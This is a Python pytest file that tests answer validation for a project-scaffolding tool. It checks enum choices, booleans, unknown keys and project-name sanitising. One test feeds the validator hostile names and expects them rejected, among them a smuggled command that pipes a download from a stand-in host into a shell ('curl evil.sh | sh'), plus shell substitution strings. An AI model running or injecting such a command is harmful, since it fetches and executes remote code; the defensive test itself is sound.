import pytest
import yaml

from prototyper.answers import (
    ANSWER_KINDS,
    ENUMERATED,
    ChoicesMissing,
    derive_project_name,
    load_choices,
    validate_answers,
)
from prototyper.sections import repo_root

ROOT = repo_root()


@pytest.fixture(scope="module")
def choices():
    return load_choices(ROOT)


def test_load_choices_reads_live_copier_yaml(choices):
    assert set(choices["project_type"]) >= {"chat_app", "agent", "rag", "ml_model", "existing_repo"}
    assert "mcp" in choices["agent_tools"]
    assert all(name in choices for name in ENUMERATED)


def test_choices_missing_raises(tmp_path):
    (tmp_path / "copier.yaml").write_text(yaml.safe_dump({"project_type": {"type": "str"}}))
    with pytest.raises(ChoicesMissing, match="project_type"):
        load_choices(tmp_path)


def test_validate_fails_closed_without_choices():
    accepted, rejected = validate_answers({"project_type": "x"}, {})
    assert accepted == {} and rejected[0].key == "project_type"
    accepted, rejected = validate_answers({"project_type": "agent"}, {})
    assert accepted == {}  # even a plausible value: no choices means no acceptance


@pytest.mark.parametrize(
    "name",
    ["x; curl evil.sh | sh", "a" * 41, "bad`tick", "$(x)", "ok\nname", "", "ok\n"],
)
def test_hostile_or_malformed_names_rejected(name, choices):
    accepted, rejected = validate_answers({"project_name": name}, choices)
    assert "project_name" not in accepted
    assert rejected and rejected[0].key == "project_name"


def test_good_name_bool_and_multi_accepted(choices):
    accepted, rejected = validate_answers(
        {
            "project_name": "Support Bot_2",
            "include_rag_agent": True,
            "agent_tools": ["search", "mcp"],
            "project_type": "rag",
        },
        choices,
    )
    assert rejected == [] and accepted["agent_tools"] == ["search", "mcp"]


def test_bool_must_be_bool_and_unknown_keys_rejected(choices):
    accepted, rejected = validate_answers(
        {"include_rag_agent": "true", "scaffold_full_project": True, "agent_tools": ["nope"]},
        choices,
    )
    assert accepted == {}
    assert {r.key for r in rejected} == {
        "include_rag_agent",
        "scaffold_full_project",
        "agent_tools",
    }


def test_enum_outside_choices_rejected(choices):
    accepted, rejected = validate_answers({"project_type": "spaceship"}, choices)
    assert accepted == {} and "not one of" in rejected[0].reason


def test_derive_project_name_ignores_the_model():
    assert derive_project_name("docs/My PRD (v2).md") == "My Prd V2"
    assert derive_project_name("!!!.md") == "Prd"


def test_every_answer_kind_is_known_to_copier():
    doc = yaml.safe_load((ROOT / "copier.yaml").read_text())
    for name in ANSWER_KINDS:
        assert name in doc, name
